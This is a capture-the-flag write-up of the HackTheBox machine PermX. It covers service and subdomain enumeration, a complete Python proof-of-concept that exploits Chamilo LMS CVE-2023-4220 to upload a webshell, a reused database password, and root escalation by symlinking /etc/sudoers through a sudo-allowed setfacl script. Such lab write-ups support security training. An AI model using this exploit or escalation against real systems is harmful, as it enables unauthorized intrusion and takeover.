---
layout: post
title: "PermX - HackTheBox"
date: 2026-08-05
description: "Full walkthrough of PermX (HTB): subdomain fuzzing, Chamilo LMS CVE-2023-4220 RCE to get a webshell, and privilege escalation to root through a setfacl script with a symlink to /etc/sudoers."
difficulty: easy
status: Retired
categories: [HackTheBox]
tags:
  - htb
  - writeup
  - web
  - rce
  - sudo-abuse
  - cve
---

### Tools

**Nmap**[^1]
**Whatweb**[^2]
**Gobuster**[^3]
**Wfuzz**[^4]
**Netcat (nc)**[^5]

---

As always, we start with an **nmap** scan to find out which ports are open on the machine

```bash
sudo nmap -sS -p- --open --min-rate 5000 -n -vvv -Pn -oG allPorts 10.129.63.86
```

Next, we run another **nmap** scan, this time on the ports that the previous scan returned; the ports are stored in the `allPorts` file

```bash
sudo nmap -sS -p22,80 -oN portsVersion 10.129.63.86
```

This scan tells us the version and service running on the target machine

```java
# Nmap 7.98 scan initiated Tue Jan 13 18:32:36 2026 as: /usr/lib/nmap/nmap -sCV -p22,80 -oN portsVersion 10.129.61.231
Nmap scan report for 10.129.61.231 (10.129.61.231)
Host is up (0.076s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 e2:5c:5d:8c:47:3e:d8:72:f7:b4:80:03:49:86:6d:ef (ECDSA)
|_  256 1f:41:02:8e:6b:17:18:9c:a0:ac:54:23:e9:71:30:17 (ED25519)
80/tcp open  http    Apache httpd 2.4.52
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Did not follow redirect to http://permx.htb
Service Info: Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue Jan 13 18:32:46 2026 -- 1 IP address (1 host up) scanned in 9.80 seconds
```

Since we can see there's a web page on port **80 (http)**, we can run a **whatweb** scan to find out which technologies it's using. But before doing that, I notice the page redirects us to the `permx.htb` domain; we have to add this domain to **/etc/hosts** to access it.

```bash
whatweb http://permx.htb --log-verbose=permx.htb
```

```java
WhatWeb report for http://permx.htb
Status    : 200 OK
Title     : eLEARNING
IP        : 10.129.63.86
Country   : RESERVED, ZZ

Summary   : Apache[2.4.52], Bootstrap, Email[permx@htb.com], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.52 (Ubuntu)], JQuery[3.4.1], Script

Detected Plugins:
[ Apache ]
	The Apache HTTP Server Project is an effort to develop and 
	maintain an open-source HTTP server for modern operating 
	systems including UNIX and Windows NT. The goal of this 
	project is to provide a secure, efficient and extensible 
	server that provides HTTP services in sync with the current 
	HTTP standards. 

	Version      : 2.4.52 (from HTTP Server Header)
	Google Dorks: (3)
	Website     : http://httpd.apache.org/

[ Bootstrap ]
	Bootstrap is an open source toolkit for developing with 
	HTML, CSS, and JS. 

	Website     : https://getbootstrap.com/

[ Email ]
	Extract email addresses. Find valid email address and 
	syntactically invalid email addresses from mailto: link 
	tags. We match syntactically invalid links containing 
	mailto: to catch anti-spam email addresses, eg. bob at 
	gmail.com. This uses the simplified email regular 
	expression from 
	http://www.regular-expressions.info/email.html for valid 
	email address matching. 

	String       : permx@htb.com

[ HTML5 ]
	HTML version 5, detected by the doctype declaration 


[ HTTPServer ]
	HTTP server plugin. This plugin also attempts to 
	identify the operating system from the server header. 

	OS           : Ubuntu Linux
	String       : Apache/2.4.52 (Ubuntu) (from server string)

[ JQuery ]
	A fast, concise, JavaScript that simplifies how to traverse 
	HTML documents, handle events, perform animations, and add 
	AJAX. 

	Version      : 3.4.1
	Website     : http://jquery.com/

[ Script ]
	This plugin detects instances of script HTML elements and 
	returns the script language/type. 


HTTP Headers:
	HTTP/1.1 200 OK
	Date: Thu, 15 Jan 2026 22:54:05 GMT
	Server: Apache/2.4.52 (Ubuntu)
	Last-Modified: Sat, 20 Jan 2024 14:59:26 GMT
	ETag: "8d56-60f61d7bd0f80-gzip"
	Accept-Ranges: bytes
	Vary: Accept-Encoding
	Content-Encoding: gzip
	Content-Length: 5712
	Connection: close
	Content-Type: text/html
```

We don't see anything interesting, let's review the page with firefox

![PermX main page](/assets/permx/Image1.png)

Since I didn't find anything interesting on the page, I decided to fuzz directories with **gobuster** to see if I could find anything

```bash
gobuster dir -u http://permx.htb -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 200 -o permx.htb
```

```java
img                  (Status: 301) [Size: 304] [--> http://permx.htb/img/]
css                  (Status: 301) [Size: 304] [--> http://permx.htb/css/]
lib                  (Status: 301) [Size: 304] [--> http://permx.htb/lib/]
js                   (Status: 301) [Size: 303] [--> http://permx.htb/js/]
```

I didn't find anything interesting, so what was left was subdomain fuzzing, but this time with **wfuzz**

```bash
wfuzz -c --hc=302 -t 200 -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.permx.htb" -u "http://permx.htb" -f subdomains.permx.htb
```

```java
Target: http://permx.htb/
Total requests: 114442
==================================================================
ID    Response   Lines      Word         Chars          Request    
==================================================================
00001:  C=200    586 L	    2466 W	  36182 Ch	  "www"
00477:  C=200    352 L	     940 W	  19347 Ch	  "lms"

Total time: 0
Processed Requests: 82506
Filtered Requests: 82501
Requests/sec.: 0
```
I found the **lms** subdomain; we also have to add this one to the **/etc/hosts** file, and this is what was inside **http://lms.permx.htb**

![Chamilo login](/assets/permx/Image2.png)

Well, nothing interesting there, it's just a Chamilo login.

While fuzzing **http://lms.permx.htb** I found the `documentation` directory, which reveals the **chamilo** version being used, which is **Chamilo 1.11**.

![Chamilo version](/assets/permx/Image3.png)

Looking for this Chamilo version, I found that it's vulnerable to [CVE-2023-4220](https://starlabs.sg/advisories/23/23-4220/). To exploit this vulnerability I used this post **https://starlabs.sg/advisories/23/23-4220/** as a reference
and developed a very simple exploit that uploads a **webshell**, and later I'll send myself a **reverse shell**

```python
#!/usr/bin/env python3

from pwn import *
from termcolor import colored
import signal
import requests
import os
import sys

BANNER = f"""
{colored('='*60, 'cyan')}

{colored('Chamilo LMS BigUpload RCE - PoC', 'green', attrs=['bold'])}

{colored('CVE:', 'yellow')} CVE-2023-4220
{colored('Vulnerability:', 'yellow')} Unrestricted File Upload
{colored('Affected:', 'yellow')} Chamilo LMS <= 1.11.x
{colored('Author:', 'yellow')} Sn0wBaall
{colored('Exploit Type:', 'yellow')} Remote Code Execution (RCE)
{colored('Reference:', 'yellow')} https://starlabs.sg/advisories/23/23-4220/

{colored('='*60, 'cyan')}
"""

print(BANNER)

def def_handler(sig, frame):
    print(f"\n{colored('[!]', 'red', attrs=['bold'])} {colored('Exit...', 'white')}")
    sys.exit(1)

signal.signal(signal.SIGINT, def_handler)

def verification(url, webshell_name):

    vuln_url = url + "/main/inc/lib/javascript/bigupload/files/"

    try:
        
        response = requests.get(url, timeout=5)

    except:
        
        log.failure("Check if the URL is valid")
        sys.exit(0)

    response = requests.get(vuln_url)

    if response.status_code != 200:
        
        print(f"{colored('[!]', 'red', attrs=['bold'])} {colored('Target is not vulnerable', 'white')}")
        sys.exit(1)

    log.success(f"Exploitable {colored(vuln_url, 'magenta')}")
    
    webshellInjection(url, vuln_url, webshell_name)

def webshellInjection(url, vuln_url, webshell_name):

    upload_url = url + "/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported"

    if not os.path.exists(webshell_name):
    
        print(f"{colored('[!]', 'red', attrs=['bold'])} {colored(webshell_name, 'magenta')} {colored('doesn\'t exist', 'white')}")
        sys.exit(1)

    f = open(f"{webshell_name}", 'r')
    webshell = f.read()

    files = {
        'bigUploadFile': (f"{webshell_name}", webshell)
    }

    try:

        request = requests.post(upload_url, files=files, timeout=10)

    except:

        log.failure(f"Error uploading {webshell_name}")
        sys.exit(1)

    if request.status_code == 200:
    
        log.success("Webshell upload successfully")
        log.info(f"{colored('Webshell path:', 'white')} {colored(vuln_url + webshell_name, 'magenta')}")

if __name__ == '__main__':

    if len(sys.argv) != 3:

        print(f"{colored('[!]', 'yellow', attrs=['bold'])} {colored('Usage:', 'white')} {colored(sys.argv[0], 'magenta')} {colored('<url>', 'cyan')} {colored('<webshell_name>', 'green')}")
        sys.exit(1)

    url = sys.argv[1]
    webshell_name = sys.argv[2]

    verification(url, webshell_name)
```

And as I said before, once I had the webshell, I sent myself a reverse shell to get access to the machine.

<video class="embed-video file" controls>
  <source src="/assets/permx/Video1.mp4" type="video/mp4">
  Your browser doesn't support HTML5 video.
</video>

I spent a while looking for a way to escalate privileges and in the end I found a database password in this file `03F6lY3uXAP2bkW8` and tried it for the **mtz** user

```txt
03F6lY3uXAP2bkW8
```

As user **mtz**, the first thing I did was run

```bash
sudo -l
```

to see if I can run any program as another user, and I found this

```bash
User mtz may run the following commands on permx:
    (ALL : ALL) NOPASSWD: /opt/acl.sh
```

Since I saw I could run **/opt/acl.sh** as root, the point was to try to use that to my advantage to escalate privileges, but first I have to understand how the script works

```bash
#!/bin/bash

if [ "$#" -ne 3 ]; then
    /usr/bin/echo "Usage: $0 user perm file"
    exit 1
fi

user="$1"
perm="$2"
target="$3"

if [[ "$target" != /home/mtz/* || "$target" == *..* ]]; then
    /usr/bin/echo "Access denied."
    exit 1
fi

# Check if the path is a file
if [ ! -f "$target" ]; then
    /usr/bin/echo "Target must be a file."
    exit 1
fi

/usr/bin/sudo /usr/bin/setfacl -m u:"$user":"$perm" "$target"
```
What this script does is that when we give it a file, it can change its permissions. But we have two problems: if the file is not in our user directory, i.e. **/home/mtz**, we can't change its permissions on its own, and path traversal is blocked.

So what I came up with is creating a symbolic link to **/etc/sudoers** so I can add mtz and allow it to run sudo without a password

```bash
mtz ALL=(ALL:ALL) NOPASSWD: ALL
```

<video class="embed-video file" controls>
  <source src="/assets/permx/Video2.mp4" type="video/mp4">
  Your browser doesn't support HTML5 video.
</video>

And that's it, with this we would have the PermX machine done

---

### Lab

[PermX](https://www.hackthebox.com/machines/permx)

[^1]:**Nmap** Manual [Link](https://nmap.org/man/es/)
[^2]:**Whatweb** Github [Link](https://github.com/urbanadventurer/WhatWeb)
[^3]:**Gobuster** Github [Link](https://github.com/OJ/gobuster)
[^4]:**Wfuzz** Github [Link](https://github.com/xmendez/wfuzz)
[^5]:**Netcat (nc)** Manual [Link](https://nmap.org/book/ncat-man.html)
